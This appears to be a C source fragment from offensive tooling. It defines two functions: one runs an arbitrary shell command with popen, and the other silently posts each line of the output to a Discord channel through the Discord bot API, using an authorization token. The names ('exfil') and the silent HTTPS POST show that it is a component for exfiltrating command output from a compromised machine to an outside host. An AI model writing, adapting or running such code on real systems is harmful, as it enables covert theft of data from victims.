void exfilDiscordHelper(char *resetToken, char *channelId, char *message){
    char *hostname = "discord.com";
    char *portNumber = "443";
    char headers[21+strlen(resetToken)+1];
    snprintf(headers, sizeof(headers), "Authorization: Bot %s\r\n", resetToken);
    char path[26+strlen(channelId)+1];
    snprintf(path, sizeof(path), "api/v10/channels/%s/messages", channelId);
    char *encoded_text= url_encode(message);
    char parameter[8+strlen(encoded_text)+1];
    snprintf(parameter, sizeof(parameter), "content=%s", encoded_text);

    POST_HTTPS_EXTRA_HEADER_SILENT(hostname, portNumber, path, headers, parameter);
}

void exfilDiscordComplete(char *command, char *resetToken, char *channelId){
    FILE *fp;
    char buffer[30000] = {0};  

    fp = popen(command, "r");
    if (fp == NULL) {
        perror("popen failed");
        exit(EXIT_FAILURE);
    }

    // Case if the command output is too large
    while(fgets(buffer, sizeof(buffer), fp) != NULL) {
        // Remove newline character if present
        size_t len = strlen(buffer);
        if (len > 0 && buffer[len - 1] == '\n') {
            buffer[len - 1] = '\0';
        }
        exfilDiscordHelper(resetToken, channelId, buffer);
    }

    fclose(fp);
}